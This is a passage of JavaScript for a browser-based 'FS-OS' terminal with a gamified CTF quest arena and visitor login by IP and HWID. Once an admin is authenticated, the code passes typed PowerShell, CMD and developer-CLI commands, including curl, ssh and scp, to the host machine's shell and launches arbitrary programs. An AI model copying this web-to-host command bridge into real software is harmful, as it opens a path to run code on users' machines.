              vData = await vResp.json().catch(() => null);
            } catch (_netErr) {
              vResp = null;
            }

            if (vResp && vResp.ok && vData && vData.ok && vData.profile) {
              const p = vData.profile;
              const prevLocalCallsign = ctfQuestState.callsign || '';
              const isSrvDefault = /^defender-[a-z0-9]{3,6}$/i.test(p.callsign || '');
              const isLocDefault = /^defender-[a-z0-9]{3,6}$/i.test(prevLocalCallsign);
              ctfQuestState.clientId = p.clientId || ctfQuestState.clientId;
              if (p.callsign && (!isSrvDefault || isLocDefault || !prevLocalCallsign)) {
                ctfQuestState.callsign = p.callsign;
              }
              if (p.roleTitle) ctfQuestState.roleTitle = p.roleTitle;
              if (p.bio) ctfQuestState.bio = p.bio;
              if (p.socialUrl) ctfQuestState.socialUrl = p.socialUrl;
              if (p.profileSubmitted) ctfQuestState.profileSubmitted = true;
              if (p.wallOfFameSubmitted) ctfQuestState.wallOfFameSubmitted = true;
              if (p.startedAt && !ctfQuestState.startedAt) ctfQuestState.startedAt = p.startedAt;
              if (!ctfQuestState.startedAt) ctfQuestState.startedAt = new Date().toISOString();
              if (p.completedAt) ctfQuestState.completedAt = p.completedAt;
              if (p.timeSpentLabel) ctfQuestState.timeSpentLabel = p.timeSpentLabel;
              if (Array.isArray(p.solvedQuests) && p.solvedQuests.length) {
                ctfQuestState.solvedQuests = [...new Set([...(ctfQuestState.solvedQuests || []), ...p.solvedQuests])];
              }
              ctfQuestState.terminalUserVerified = true;
              ctfQuestState.terminalAuthMethod = vData.authMethod || 'ip-login';
              ctfQuestState.terminalAuthIdentity = vData.authIdentity || suppliedLow;
              ctfQuestState.terminalAuthProof = vData.authProof || '';
              ctfQuestState.hwidTag = p.hwidTag || machineId.slice(0, 9);
              ctfQuestState.ipLockStatus = p.ipLockStatus || 'VERIFIED_1IP_HWID';
              recalcCtfProgress();
              saveCtfQuestState();
              // Immediately push merged local solves & XP so the server never shows 0 XP after login!
              syncCtfLeaderboardProfile();
              if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
              grantVisitorClearance(
                vData.authMethod === 'callsign-login'
                  ? `Owner Username "${ctfQuestState.callsign}" + 1-IP & HWID Verified (${ctfQuestState.hwidTag})`
                  : `Live Machine IP + HWID Verified (${ctfQuestState.hwidTag}) — ${ctfQuestState.xp} XP Synced to Wall of Fame`
              );
              return;
            }

            if (vData && vData.ok === false) {
              playHudSfx('tty-deny');
              printLine(vData.error || '[FS-AUTH // ACCESS DENIED] Identity or IP Lock verification failed.', 'warn');
              if (vData.code === 'UNKNOWN_OPERATOR_HANDLE') {
                printLine('[TIP] Authenticate with your own live IP endpoint first ("myip" / "ifconfig"), then submit your unique Hall of Fame username inside "MY PROFILE & FINISHED"!', 'sys');
              }
              return;
            }
          }

          // Strict offline fallback (ONLY allows exact live IP match on local device — never arbitrary usernames offline!)
          const liveIps = getKnownLiveVisitorIps();
          if (suppliedLow && liveIps.includes(suppliedLow)) {
            const proof = await computeTerminalAuthProof('ip-login', suppliedLow);
            ctfQuestState.terminalUserVerified = true;
            ctfQuestState.terminalAuthMethod = 'ip-login';
            ctfQuestState.terminalAuthIdentity = suppliedLow;
            ctfQuestState.terminalAuthProof = proof;
            saveCtfQuestState();
            reportTerminalProbe('login users [VERIFIED_LIVE_IP]', 'VISITOR_UNLOCKED');
            grantVisitorClearance('Live Machine IP Verified — Terminal User Clearance Active');
            return;
          }

          reportTerminalProbe(cleaned, 'FAILED_NODE_BIND_AUTH');
          playHudSfx('tty-deny');
          printLine('[FS-AUTH // IDENTITY MISMATCH] Supplied parameter does not match your real live IP address or IP-locked registered username. Attempt logged.', 'warn');
          printLine('[RECON HINT] Inspect your active node via "myip" / "ifconfig" / "whoami", then retry personal binding.', 'sys');
          return;
        }

        reportTerminalProbe(cleaned, 'FAILED_AUTH');
        playHudSfx('tty-deny');
        printLine('[GATE DENIED] Sequence rejected by FS-SHIELD. Probe recorded.', 'warn');
        printLine('[QUEST] Crack the operator login sequence or earn clearance rank through real skill — type "quests", "ls", "myip", or "challenge".', 'sys');
        return;
      }

      cmdHistory.push(cleaned);
      if (cmdHistory.length > 50) cmdHistory.shift();
      historyIdx = -1;

      printLine(`${promptPrefixEl.textContent} ${cleaned}`, 'user');

      const parts = normalized.split(' ');
      const cmd = parts[0];
      const arg = parts[1] || '';
      const restArgs = cleaned.slice(cmd.length).trim();

      // 3-Layer Randomized Cybersecurity Professional CTF Labyrinth (Available for Guests, Visitors & Admins!)
      if (cmd === 'challenge' || cmd === 'ctf' || cmd === 'labyrinth') {
        playHudSfx('tty-exec');
        if (arg === 'next' || arg === 'new' || arg === 'random') {
          rotateCtfChallenge();
        } else if (arg === 'reset') {
          ctfStageIdx = 0;
          hintUsedThisLayer = false;
        }
        reportTerminalProbe(cleaned, 'CHALLENGE_VIEWED');
        printActiveCtfChallenge();
        return;
      }

      if (cmd === 'hint') {
        playHudSfx('tty-exec');
        const activeQuest = getActiveQuest();
        const ch = getActiveCtfChallenge();
        reportTerminalProbe(cleaned, 'CHALLENGE_HINT');
        if (activeQuest && !ctfQuestState.solvedQuests.includes(activeQuest.id)) {
          printLine(`[QUEST HINT // ${activeQuest.id} (${activeQuest.tierLabel} • ${activeQuest.category || activeQuest.domain})] ${activeQuest.hint}`, 'sys');
          if (activeQuest.missionType === 'live-action') {
            printLine(`[⚡ LIVE ACTION MISSION] Execute the real terminal command directly in TTY0 — NO "flag" command needed!`, 'ok');
          } else if (activeQuest.toolHint && activeQuest.toolHint !== 'status') {
            printLine(`[SUGGESTED CLI TOOL] Try built-in "${activeQuest.toolHint}" or "codec" (run "tools" for all 95+ commands) • Submit via "flag <FS{...}>"`, 'dim');
          }
          return;
        }
        if (hintUsedThisLayer) {
          printLine(`[HINT LIMIT // ${ch.id}] Nudge already issued for Layer ${ctfStageIdx + 1}/3 — try "challenge next" or "hop next".`, 'warn');
        } else {
          hintUsedThisLayer = true;
          printLine(`[DRILL HINT // LAYER ${ctfStageIdx + 1}/3 :: ${ch.id}] ${ch.hint}`, 'sys');
          printLine('Submit your solution using: verify <answer>', 'dim');
        }
        return;
      }

      // Built-in Sandboxed 200-Quest Training Arena, Plot Twist Engine & Full Crypto/Codec Suite (Works for Guests, Visitors AND Admins!)
      if (tryRunCtfToolkitCommand(cmd, restArgs, cleaned)) {
        return;
      }

      if (cmd === 'verify' || cmd === 'solve' || cmd === 'answer' || cmd === 'flag') {
        const ch = getActiveCtfChallenge();
        const activeQuest = getActiveQuest();
        const attempt = restArgs.toLowerCase().replace(/\s+/g, ' ').trim();
        if (!attempt) {
          playHudSfx('tty-deny');
          printLine(`[USAGE] Submit active Quest flag ("flag <answer>") or Drill answer ("verify <answer>").`, 'warn');
          return;
        }

        // If active quest is ALREADY SOLVED, auto-skip so users never repeat solved quests!
        if (activeQuest && ctfQuestState.solvedQuests.includes(activeQuest.id)) {
          const nextUnsolved = findNextUnsolvedQuest('', activeQuest.num);
          playHudSfx('tty-exec');
          printLine(`[✓ ALREADY SOLVED // ${activeQuest.id}] You already conquered ${activeQuest.title} — no need to retake it!`, 'ok');
          if (nextUnsolved) {
            ctfQuestState.activeQuestNum = nextUnsolved.num;
            saveCtfQuestState();
            if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
            printLine(`[AUTO-HOP -> ${nextUnsolved.id} // ${nextUnsolved.tierLabel} • +${nextUnsolved.xp} XP] ${nextUnsolved.title}`, 'access');
            printLine(`TASK: ${nextUnsolved.prompt}`, 'sys');
          }
          return;
        }

        // 1. Check 250-Mission Hands-On CTF Campaign FIRST (Active Quest OR any unlocked unsolved unique FS{...} flag!)
        if (activeQuest && isQuestUnlocked(activeQuest) && activeQuest.answers.includes(attempt)) {
          completeActiveCtfQuest(activeQuest, 'flag', cleaned, false);
          return;
        }
        if (/^fs\{[a-z0-9_.-]{4,}\}$/i.test(attempt)) {
          const matchedAny = CTF_QUEST_CHAIN.find((q) => isQuestUnlocked(q) && !ctfQuestState.solvedQuests.includes(q.id) && q.answers.includes(attempt));
          if (matchedAny) {
            completeActiveCtfQuest(matchedAny, 'flag', cleaned, true);
            return;
          }
        }

        // 1b. Check Separated Pro Competition Arena (80 Serious Challenges • 8 Tracks) if inProMode or matching any Pro FS{...} flag!
        if (PRO_CHALLENGES.length) {
          const activePro = getActiveProChallenge();
          if (proArenaState.inProMode && activePro && activePro.answers.includes(attempt)) {
            completeProChallenge(activePro, cleaned);
            return;
          }
          if (/^fs\{[a-z0-9_.!-]{4,}\}$/i.test(attempt)) {
            const matchedPro = PRO_CHALLENGES.find((c) => c.answers.includes(attempt));
            if (matchedPro) {
              completeProChallenge(matchedPro, cleaned);
              return;
            }
          }
        }

        // 2. Check 3-Layer 18-Module Randomized CTF Drill!
        if (ch.answers.includes(attempt)) {
          if (getTerminalRole() === 'user') {
            ctfQuestState.xp += 50;
            ctfQuestState.rank = computeCtfRank(ctfQuestState.solvedQuests, ctfQuestState.xp);
            saveCtfQuestState();
            reportTerminalProbe(cleaned, 'CHALLENGE_SOLVED');
            printLine(`[BONUS DRILL CLEARED // ${ch.id}] +50 Bonus XP! Rotate via "challenge next" or continue ${CTF_QUEST_CHAIN.length}-Quest Campaign via "hop next".`, 'ok');
            if (typeof syncCtfMultiHudSeals === 'function') syncCtfMultiHudSeals();
            return;
          }
          if (ctfStageIdx < 2) {
            const clearedLayer = ctfStageIdx + 1;
            ctfQuestState.xp += 100;
            ctfQuestState.rank = Math.max(ctfQuestState.rank, clearedLayer);
            saveCtfQuestState();
            reportTerminalProbe(cleaned, 'CHALLENGE_STAGE_CLEARED', { challengeStage: clearedLayer });
            playHudSfx('tty-auth-ok');
            ctfStageIdx += 1;
            hintUsedThisLayer = false;
            printLine(`[SEAL ${clearedLayer}/3 BREACHED // ${ch.id}] +100 XP! Elevated to ${CTF_RANKS[ctfQuestState.rank]}...`, 'ok');
            printActiveCtfChallenge();
            if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
            return;
          }
          ctfQuestState.xp += 150;
          ctfQuestState.rank = Math.max(ctfQuestState.rank, 3);
          saveCtfQuestState();
          reportTerminalProbe(cleaned, 'CHALLENGE_SOLVED', { challengeStage: 3 });
          printLine(`[FINAL SEAL 3/3 BREACHED // ${ch.id}] All 3 Labyrinth CTF layers decrypted!`, 'ok');
          ctfStageIdx = 0;
          hintUsedThisLayer = false;
          if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
          grantVisitorClearance('3-Layer Labyrinth CTF Cleared — Sector Mirage Granted', true);
          return;
        }
        reportTerminalProbe(cleaned, 'CHALLENGE_FAILED');
        playHudSfx('tty-deny');
        printLine(`[SEAL HELD] "${attempt}" did not match ${activeQuest?.id || 'CTF-001'} or ${ch.id}. Try "hint", "tools", or "hop next".`, 'warn');
        return;
      }

      // Mobile & Desktop 1-Tap Toggle for the 6-Panel Animated Multi-HUD CTF Guide Stage
      if (!terminalUnlocked && (cmd === 'ctf-hud' || cmd === 'hud' || cmd === 'guide' || cmd === 'mechanics')) {
        playHudSfx('tty-exec');
        if (typeof toggleMobileCtfHudDrawer === 'function') {
          toggleMobileCtfHudDrawer(true);
        }
        printLine('[MULTI-HUD] 6-Panel Holographic CTF Mechanics & Playbook Matrix active.', 'ok');
        return;
      }

      if (cmd === 'clear' || cmd === 'cls') {
        playHudSfx('tty-exec');
        outputEl.textContent = '';
        printLine(terminalUnlocked ? 'TTY0 buffer cleared. Companion Deck remains active.' : 'Console buffer cleared. Type "help" for directives.', 'dim');
        return;
      }

      if (cmd === 'exit') {
        playHudSfx('close');
        closeOverlay(overlay);
        return;
      }

      if (cmd === 'status') {
        playHudSfx('tty-exec');
        const fps = global.FS_HOLO ? global.FS_HOLO.getFps() : 60;
        const aes = global.FS_SOURCE_GUARD && global.FS_SOURCE_GUARD.isAesVerified() ? 'AES-256-GCM VERIFIED' : 'AES-256-GCM READY';
        printLine(`TERMINAL : FS-OS // TERMINAL REV 3.0 (${terminalUnlocked ? 'AGENTIC CYBERDECK ACTIVE' : 'RESTRICTED MODE'})`, 'ok');
        printLine(`VIEWPORT : ${global.innerWidth}x${global.innerHeight} @ ${fps} FPS`, 'sys');
        printLine(`CRYPTO   : ${aes} // STRICT CSP ENFORCED`, 'ok');
        if (terminalUnlocked) {
          printLine(`HOST PC  : ${hostAuthState.authenticated ? `AUTHENTICATED (${hostAuthState.sysinfo?.hostname || 'LOCALHOST'})` : 'LOCKED (Run "auth" or log into /fs-command-vault)'}`, hostAuthState.authenticated ? 'ok' : 'warn');
          setCompanionOpen(true, 'sysmon');
        }
        return;
      }

      if (cmd === 'nav' || cmd === 'navigate') {
        playHudSfx('open');
        closeOverlay(overlay);
        if (global.FS_WORLD && typeof global.FS_WORLD.openNavigator === 'function') {
          global.FS_WORLD.openNavigator('route');
        }
        return;
      }

      if (cmd === 'help' && !terminalUnlocked) {
        const isVisitor = getTerminalRole() === 'user' || isFullWorldAuthorized();
        playHudSfx('tty-exec');
        printLine(isVisitor ? `SECTOR MIRAGE & ${CTF_QUEST_CHAIN.length}-MISSION FS-OS CYBER-RANGE ARENA (mirage@fs-os):` : `${CTF_QUEST_CHAIN.length}-MISSION FS-OS HANDS-ON CTF ARENA (9 CATEGORIES • fs-os@tty0):`, 'ok');
        printLine('  path / notes       — Recommended Beginner Path (9 Categories) & Personal CTF Investigation Notebook', 'ok');
        printLine(`  quests [cat|tier]  — Browse ${CTF_QUEST_CHAIN.length} missions (web|crypto|forensics|osint|reversing|pwn|stego|misc|mobile|live)`, 'ok');
        printLine('  nmap / dirb / curl — Scan 12 Virtual Lab VMs, discover directories & inspect live HTTP headers/APIs', 'access');
        printLine('  ls/cd/cat/grep/ps  — Real virtual Linux shell: ps aux, ss -tulnp, pcap, chmod, kill -9, rm, ufw, patch', 'access');
        printLine('  dig / tls-cert     — OSINT Lab: passive DNS, CT-Log SANs, whois-lab, git-log', 'sys');
        printLine('  objdump / checksec — Reversing & Binary Defense Lab: objdump, decompile, checksec, gdb-lab', 'sys');
        printLine('  exiftool / binwalk — Stego & Mobile/HW Lab: exiftool, binwalk, stego, apk-inspect, firmware-inspect', 'sys');
        printLine('  codec / autodecode — 67-Tool Offline Crypto & Codec Workbench (ROT13..AES-256-GCM..XOR Brute 256)', 'ok');
        printLine('  vpn-guide / boxes  — Lab VPN Setup (WireGuard/OpenVPN) -> Unlock all 12 Isolated 10.10.x.x Lab VMs', 'warn');
        printLine(`  hop <1-${CTF_QUEST_CHAIN.length}|next>   — Jump to any mission • Live Action missions auto-verify on command!`, 'ok');
        printLine('  twist / wof / rank — Live Incident Plot Twists, Official Wall of Fame (#1 WhiteHatDev) & Career Rank', 'sys');
        if (isVisitor) {
          printLine('  world / vdisplay / cctv / anon / browser / leak / logout — Unlocked modules', 'ok');
        }
        printLine('  tools / nav / status / clear / exit — Full 95+ tool list, GPS Nav, or close deck', 'dim');
        return;
      }

      if (!terminalUnlocked) {
        const isVisitor = getTerminalRole() === 'user';
        if (isVisitor && (cmd === 'vdisplay' || cmd === 'vscreen' || cmd === 'desktop')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          return;
        }
        if (isVisitor && (cmd === 'cctv' || cmd === 'vcctv')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          setTimeout(() => launchVirtualApp('vcctv'), 120);
          return;
        }
        if (isVisitor && (cmd === 'anon' || cmd === 'vanon' || cmd === 'anonymous')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          setTimeout(() => launchVirtualApp('vanon'), 120);
          return;
        }
        if (isVisitor && (cmd === 'browser' || cmd === 'vbrowser')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          setTimeout(() => launchVirtualApp('vbrowser'), 120);
          return;
        }
        if (isVisitor && (cmd === 'leak' || cmd === 'vleak' || cmd === 'leakcheck')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          setTimeout(() => launchVirtualApp('vleak'), 120);
          return;
        }
        if (isVisitor && cmd === 'world') {
          playHudSfx('open');
          closeOverlay(overlay);
          if (global.FS_WORLD && typeof global.FS_WORLD.open === 'function') global.FS_WORLD.open();
          return;
        }
        if (isVisitor && cmd === 'whoami') {
          playHudSfx('tty-exec');
          printLine(`mirage@fs-os (${CTF_RANKS[Math.max(3, ctfQuestState.rank)]} • ${ctfQuestState.xp} XP • Sector Mirage Active — type "quests" to climb toward Rank 5!)`, 'ok');
          return;
        }
        if (isVisitor && cmd === 'logout') {
          resetVDisplaySession(false);
          setTerminalRole('');
          toggleVirtualDisplay(false);
          syncTerminalLockUi();
          if (global.FS_WORLD && typeof global.FS_WORLD.close === 'function') global.FS_WORLD.close();
          printLine('[MIRAGE] Sector Mirage session sealed cleanly.', 'warn');
          return;
        }
        reportTerminalProbe(cleaned, isVisitor ? 'ADMIN_RESTRICTED_PROBE' : 'BLOCKED');
        playHudSfx('tty-deny');
        if (!renderEnigmaticDecoyResponse(cleaned, cmd, normalized)) {
          printLine(
            isVisitor
              ? `[SECTOR MIRAGE // SEALED] Directive "${cmd}" did not match an unlocked module. Type "quests", "tools", or "ls" to inspect deeper CTF artifacts.`
              : `[SEALED LABYRINTH // RANK ${ctfQuestState.rank}/5] Directive "${cmd}" did not unlock a gate. Type "quests", "ls", "tools", or "challenge" to test your skills.`,
            'warn'
          );
        }
        return;
      }

      // --- DIRECT HOST SHELL MODE & FULL DEVELOPER CLI ROUTER (python, pip, node, npm, npx, git, gh, winget, etc.) ---
      const DEV_CLI_CMDS = new Set([
        'python', 'python3', 'py', 'pip', 'pip3', 'node', 'npm', 'npx', 'yarn', 'pnpm',
        'git', 'gh', 'winget', 'choco', 'dotnet', 'java', 'javac', 'cargo', 'rustc',
        'go', 'docker', 'wsl', 'curl', 'ssh', 'scp', 'tar', 'where', 'composer', 'php'
      ]);
      if (DEV_CLI_CMDS.has(cmd)) {
        runHostShellCommand('powershell', cleaned);
        return;
      }
      if ((activeShellMode === 'powershell' || activeShellMode === 'cmd') && !['fs-os', 'logout', 'deck', 'auth', 'help', 'update', 'settings', 'config', 'programs', 'apps', 'vdisplay', 'vscreen', 'desktop', 'keyboard', 'kbd', 'dock-kbd', 'reset-layout', 'intro', 'reboot', 'world'].includes(cmd)) {
        runHostShellCommand(activeShellMode, cleaned);
        return;
      }

      // --- SMART AGENTIC NATURAL-LANGUAGE INTENT & UNIVERSAL PROGRAM ROUTER ---
      if (cmd === 'agent' || /^(open|launch|start|show|check|list|run)\s+/.test(normalized)) {
        const phrase = cmd === 'agent' ? restArgs.toLowerCase() : normalized;
        if (/^(open|launch|start)\s+(google\s*browser|chrome|google|browser)(\s+https?:\/\/\S+)?/.test(phrase)) {
          const urlMatch = cleaned.match(/https?:\/\/\S+/i);
          printLine('[FS-AGENT] Intent: Launch Desktop Web Browser -> Dispatching Host Launcher...', 'access');
          launchHostApp('chrome', urlMatch ? urlMatch[0] : 'https://www.google.com');
          return;
        }
        if (/^(launch|start)\s+(powershell|pwsh|cmd)\s+window$/.test(phrase)) {
          const targetShell = phrase.includes('cmd') ? 'cmd' : 'powershell';
          printLine(`[FS-AGENT] Intent: Spawn Native ${targetShell.toUpperCase()} Desktop Window...`, 'access');
          launchHostApp(targetShell);
          return;
        }
        if (/^(open|run|start|launch)\s+(powershell|pwsh)\b(.*)$/.test(phrase)) {
          const sub = cleaned.replace(/^(agent\s+)?(open|run|start|launch)\s+(powershell|pwsh)\s*/i, '').trim();
          printLine('[FS-AGENT] Intent: Activating Authentic Windows PowerShell Console Stage...', 'access');
          enterPowerShellConsole(sub);
          return;
        }
        if (/^(open|run|start|launch)\s+cmd\b(.*)$/.test(phrase)) {
          const sub = cleaned.replace(/^(agent\s+)?(open|run|start|launch)\s+cmd\s*/i, '').trim();
          printLine('[FS-AGENT] Intent: Activating Real Windows CMD Console Stage...', 'access');
          enterCmdConsole(sub);
          return;
        }
        if (/update|upgrade|refresh/.test(phrase)) {
          runDeckUpdate(false);
          return;
        }
        if (/setting|config|theme|font/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Opening Cyberdeck Configuration Studio...', 'access');
          setCompanionOpen(true, 'settings');
          return;
        }
        if (/program|apps|application|software/.test(phrase) && !/^(open|launch|start|run)\s+/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Loading Host Computer Programs Catalog...', 'access');
          setCompanionOpen(true, 'programs');
          if (hostAuthState.authenticated && !hostAuthState.programsData) fetchHostPrograms();
          return;
        }
        if (/files|folder|directory/.test(phrase) && !/^(open|launch|start)\s+(explorer|files|folder)$/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Mount Real Host Directory Explorer in Center Stage...', 'access');
          fetchHostDirectory('');
          return;
        }
        if (/cpu|ram|memory|hardware|system|sysmon/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Open Real-Time Host Hardware Monitor in Center Stage...', 'access');
          fetchHostSysinfo(true);
          setCompanionOpen(true, 'sysmon');
          return;
        }
        if (/ip\s*address|network|ifconfig/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Open Full Network & IP Telemetry Matrix...', 'access');
          setCompanionOpen(true, 'network');
          return;
        }
        if (/satellite/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Open Live 322 3D Satellites Telemetry Table...', 'access');
          setCompanionOpen(true, 'satellites');
          fetchSatellitesForDeck();
          return;
        }
        if (/threat|attack|cyber/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Open Real-Time Global Cyber Attacks Matrix...', 'access');
          setCompanionOpen(true, 'threats');
          fetchThreatsForDeck();
          return;
        }
        // Universal Localhost Program Launcher: `open <any program>`, `run <any program>`, `start <any program>`, `launch <any program>`
        if (/^(open|launch|start|run)\s+/.test(phrase)) {
          const targetProg = cleaned.replace(/^(agent\s+)?(open|launch|start|run)\s+/i, '').trim();
          if (targetProg) {
            printLine(`[FS-AGENT] Universal Host Launcher -> "${targetProg}"...`, 'access');
            launchHostApp(targetProg);
            return;
          }
        }
      }

      playDeckSfx('tty-exec');

      const routes = {
        home: 'index.html',
        landing: 'index.html',
        gallery: 'gallery.html',
        projects: 'gallery.html',
        crafts: 'gallery.html',
        store: 'store.html',
        about: 'about.html',
        security: 'security.html',
        contact: 'about.html#contact-sector',
        privacy: 'privacy-policy.html',
        terms: 'terms.html'
      };

      if (cmd === 'help') {
        printLine(`TERMINAL DECK // FS-OS // CYBERDECK v${deckManifest.version || '12.0.0'} DIRECTIVES:`, 'ok');
        printLine('  [SYSTEM / CFG] update | vdisplay [full|hide] | keyboard / kbd | dock-kbd | reset-layout | intro | settings', 'ok');
        printLine('  [DEV / SHELL]  python [args] | pip [args] | node [args] | npm [args] | git [args] | gh [args] | powershell | cmd', 'ok');
        printLine('  [PC PROGRAMS]  programs | apps | open <any-app> | run <any-app> | launch <any-app>', 'sys');
        printLine('  [FILES / SYS]  files / dir / ls | cd <path> | neofetch / sysmon | ps | top | dmesg', 'sys');
        printLine('  [TELEMETRY]    ip | ifconfig | netstat | ping | satellites | threats | scan <domain> | audit', 'sys');
        printLine('  [PLATFORM]     world | incidents | archive | stats | defense | goto <page> | logout', 'sys');
      } else if (cmd === 'vdisplay' || cmd === 'vscreen' || cmd === 'desktop') {
        if (arg === 'hide' || arg === 'off' || arg === 'close') {
          toggleVirtualDisplay(false);
          printLine('[VIRTUAL DISPLAY] Virtual Screen Display hidden.', 'ok');
        } else if (arg === 'full' || arg === 'fullscreen') {
          toggleVirtualDisplay(true, true, true);
          printLine('[VIRTUAL DISPLAY] Booting CyberDeckOS v12.0 NEON APEX in FULL SCREEN MODE (3.2s fast boot)...', 'ok');
        } else {
          toggleVirtualDisplay(true, false, true);
          printLine('[VIRTUAL DISPLAY] Booting CyberDeckOS v12.0 NEON APEX Virtual Screen Display (3.2s fast boot)...', 'ok');
        }
      } else if (cmd === 'update' || cmd === 'fs-update' || cmd === 'upgrade') {
        if (['git', 'github', 'npm', 'all', 'full', 'backup'].includes(arg)) {
          const modeMap = arg === 'github' ? 'git' : arg === 'full' ? 'all' : arg;
          const targetArg = parts[2] || 'all';
          runDeckRepoUpdate(modeMap, targetArg);
        } else {
          runDeckUpdate(false);
        }
      } else if (cmd === 'backup') {
        runDeckRepoUpdate('backup', arg || 'all');
      } else if (cmd === 'keyboard' || cmd === 'kbd') {
        toggleFloatingKeyboard();
        printLine(`[TOUCH KEYBOARD] Touch-Screen Keyboard ${kbdVisible ? (deckLayout.kbdDocked ? 'DOCKED' : 'FLOATING') : 'HIDDEN'}.`, 'ok');
      } else if (cmd === 'dock-kbd' || cmd === 'undock-kbd') {
        toggleKeyboardDock();
        printLine(`[TOUCH KEYBOARD] Keyboard switched to ${deckLayout.kbdDocked ? 'DOCKED AUTO-FIT' : 'UNDOCKED FLOATING'} mode.`, 'ok');
      } else if (cmd === 'reset-layout' || cmd === 'layout') {
        resetDeckLayout();
      } else if (cmd === 'intro' || cmd === 'reboot') {
        playCyberdeckIntro(null, true);
        printLine('[KERNEL] Replaying Futuristic Softwares Cinematic Matrix & 3D Earth Splash...', 'access');
      } else if (cmd === 'settings' || cmd === 'config') {
        setCompanionOpen(true, 'settings');
        printLine('[CONFIG] Cyberdeck Configuration Studio opened in Center Stage.', 'ok');
      } else if (cmd === 'theme') {
        const key = arg.toLowerCase();
        if (!key || !DECK_THEMES[key]) {
          printLine(`Available Cyberdeck Themes: ${Object.keys(DECK_THEMES).join(', ')}`, 'sys');
          printLine('Usage: theme matrix-green  (or open "settings")', 'dim');
        } else {
          const t = DECK_THEMES[key];
          deckPrefs.theme = key;
          deckPrefs.accentColor = t.accent;
          deckPrefs.fontColor = t.fg;
          saveDeckPrefs();
          applyDeckPrefsToDom();
          renderBottomDockCards();
          if (activeDeckTab === 'settings') renderCompanionBody();
          printLine(`[THEME] Applied Cyberdeck theme: ${t.name}.`, 'ok');
        }
      } else if (cmd === 'fontsize') {
        const sz = Number(arg);
        if (!Number.isFinite(sz) || sz < 10 || sz > 18) {
          printLine('Usage: fontsize <10..18>  (e.g. fontsize 14)', 'warn');
        } else {
          deckPrefs.fontSize = Math.round(sz);
          saveDeckPrefs();
          applyDeckPrefsToDom();
          renderBottomDockCards();
          if (activeDeckTab === 'settings') renderCompanionBody();
          printLine(`[FONT] Terminal font size set to ${deckPrefs.fontSize}px.`, 'ok');
        }
      } else if (cmd === 'programs' || cmd === 'apps') {
        setCompanionOpen(true, 'programs');
        if (hostAuthState.authenticated) {
          fetchHostPrograms().then((d) => {
            if (d) printLine(`[PROGRAMS] Indexed ${d.total} real PC applications & Windows tools in Center Stage.`, 'ok');
          });
        } else {
          printLine('[PROGRAMS] Program Launcher opened in Center Stage (AUTH HOST to scan all Windows Start Menu apps).', 'sys');
        }
      } else if (cmd === 'fs-os') {
        activeShellMode = 'fs-os';
        syncTerminalLockUi();
        printLine('[SHELL MODE] Returned to FS-OS Agentic console.', 'ok');
      } else if (cmd === 'deck') {
        setCompanionOpen(!companionVisible);
        printLine(`[HUD DECK] Full-Screen Cyberdeck OS ${companionVisible ? 'ACTIVATED' : 'MINIMIZED'}.`, 'ok');
      } else if (cmd === 'auth') {
        if (hostAuthState.authenticated) {
          printLine(`[HOST BRIDGE] Already cryptographically verified on ${hostAuthState.sysinfo?.hostname || 'localhost'}.`, 'ok');
          setCompanionOpen(true, 'sysmon');
        } else {
          hostAuthState.showAuthBox = true;
          setCompanionOpen(true, 'sysmon');
          printLine('[HOST AUTH] Enter your Admin Vault credentials in the masked form to unlock real Host PC PowerShell & Program Launcher.', 'access');
        }
      } else if (cmd === 'powershell' || cmd === 'pwsh') {
        enterPowerShellConsole(restArgs);
      } else if (cmd === 'cmd') {
        enterCmdConsole(restArgs);
      } else if (cmd === 'files' || cmd === 'dir') {
        if (hostAuthState.authenticated) {
          fetchHostDirectory(restArgs || '');
        } else {
          setCompanionOpen(true, 'files');
          printLine('README.md   manifest.txt   security.conf   status.log  (Authenticate Host Bridge for real PC folders)', 'sys');
        }
      } else if (cmd === 'cd') {
        if (hostAuthState.authenticated) {
          fetchHostDirectory(restArgs || '');
        } else {
          printLine('[HOST BRIDGE REQUIRED] Run "auth" on localhost to navigate real main-computer directories.', 'warn');
        }
      } else if (cmd === 'logout') {
        adminArenaMode = false;
        terminalUnlocked = false;
        setTerminalAuthorized(false);
        activeShellMode = 'fs-os';
        setCompanionOpen(false);
        if (typeof stopCtfMultiHud === 'function') stopCtfMultiHud();
        syncTerminalLockUi();
        if (global.FS_WORLD && typeof global.FS_WORLD.close === 'function') global.FS_WORLD.close();
        printLine('[PAM] Admin Cyberdeck & WORLD OSINT session closed. Returned to restricted guest shell.', 'warn');
      } else if (cmd === 'neofetch' || cmd === 'sysmon') {
        setCompanionOpen(true, 'sysmon');
        if (hostAuthState.authenticated) fetchHostSysinfo(true);
        const fps = global.FS_HOLO ? global.FS_HOLO.getFps() : 60;
        const sats = global.FS_HOLO && global.FS_HOLO.getSatellites ? global.FS_HOLO.getSatellites().length : 0;
        streamLines([
          ['   ███████╗███████╗      root@fs-os', 'ok'],
          ['   ██╔════╝██╔════╝      -----------------------------', 'ok'],
          ['   █████╗  ███████╗      OS       : FS-OS Agentic Cyberdeck Rev 3.0', 'sys'],
          ['   ██╔══╝  ╚════██║      Operator : Team White Hat', 'sys'],
          [`   ██║     ███████║      Display  : ${global.innerWidth}x${global.innerHeight} @ ${fps} FPS`, 'sys'],
          [`   ╚═╝     ╚══════╝      Orbital  : ${sats} Live 3D Satellites`, 'ok'],
          ['                         Deck     : Full Hardware Telemetry Opened in Companion HUD ->', 'access']
        ], 24);
      } else if (cmd === 'uname') {
        const si = hostAuthState.sysinfo;
